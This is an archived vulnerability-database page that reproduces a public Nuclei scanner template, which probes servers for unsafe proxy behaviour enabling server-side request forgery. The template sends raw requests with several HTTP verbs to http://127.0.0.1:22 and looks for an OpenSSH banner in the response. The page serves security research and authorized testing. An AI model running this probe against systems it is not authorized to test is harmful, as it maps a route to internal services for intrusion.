---
title: 'ssrf-via-proxy: SSRF via Proxy Unsafe'
cve: ''
severity: ''
type: ''
vendor: ''
product: ssrf-via-proxy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/ssrf-via-proxy.yaml
biupoc_url: https://poc.biu.life/ti/x_aAhI6UPGj6-j0EOZo4RgE2ZJN0AKX9wu559l--A1f9MrHc1XpV3944YdiqhuptHmUjYRIljp99
references:
- https://s4e.io/tools/ssrf-via-proxy-unsafe-fuzzing-scanner
- https://github.com/miniflux/v2/security/advisories/GHSA-xwh2-742g-w3wp
- https://nvd.nist.gov/vuln/detail/CVE-2026-33407
- https://www.codeant.ai/vulnerability-database/cve-2026-33407
- https://advisories.gitlab.com/pkg/golang/miniflux.app/v2/CVE-2026-21885/
- https://stack.watch/vuln/CVE-2026-0600/
- https://github.com/bcoles/ssrf_proxy
- https://portswigger.net/web-security/ssrf
- https://medium.com/@rajpatel.mscit22/server-side-request-forgery-ssrf-turning-your-server-into-a-proxy-1dac47637df6
- https://www.thehacker.recipes/web/inputs/ssrf/
---

# ssrf-via-proxy: SSRF via Proxy Unsafe

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x_aAhI6UPGj6-j0EOZo4RgE2ZJN0AKX9wu559l--A1f9MrHc1XpV3944YdiqhuptHmUjYRIljp99) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **影响产品**：ssrf-via-proxy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ssrf-via-proxy

info:
  name: SSRF via Proxy Unsafe
  author: geeknik,petergrifin
  severity: unknown
  reference:
    - https://github.com/geeknik/the-nuclei-templates/blob/main/ssrf-by-proxy.yaml
    - https://twitter.com/HusseiN98D/status/1649006265450782720
    - https://twitter.com/ImoJOnDz/status/1649089777629827072
  metadata:
    max-request: 9
  tags: ssrf,proxy,oast,fuzz,fuzzing,vuln

http:
  - payloads:
      verb:
        - GET
        - HEAD
        - POST
        - PUT
        - DELETE
        - CONNECT
        - OPTIONS
        - TRACE
        - PATCH
    raw:
      - |+
        {{verb}} http://127.0.0.1:22 HTTP/1.1
        Host: {{Hostname}}

    stop-at-first-match: true
    unsafe: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Protocol mismatch"
          - "OpenSSH"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022064cf1b249bf50c50a62098e075f67bff5db266d0d0263f08a6e91ba01ada44b6022100bb5ed1aae508cdf7f1c0951d01fea54f78779ae4097d084cabd865847bb2f3a3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ssrf-via-proxy-ssrf-via-proxy-unsafe.yaml`](../../pocs/2025/2025_ssrf-via-proxy-ssrf-via-proxy-unsafe.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/ssrf-via-proxy.yaml
- https://s4e.io/tools/ssrf-via-proxy-unsafe-fuzzing-scanner
- https://github.com/miniflux/v2/security/advisories/GHSA-xwh2-742g-w3wp
- https://nvd.nist.gov/vuln/detail/CVE-2026-33407
- https://www.codeant.ai/vulnerability-database/cve-2026-33407
- https://advisories.gitlab.com/pkg/golang/miniflux.app/v2/CVE-2026-21885/
- https://stack.watch/vuln/CVE-2026-0600/
- https://github.com/bcoles/ssrf_proxy
- https://portswigger.net/web-security/ssrf
- https://medium.com/@rajpatel.mscit22/server-side-request-forgery-ssrf-turning-your-server-into-a-proxy-1dac47637df6
- https://www.thehacker.recipes/web/inputs/ssrf/
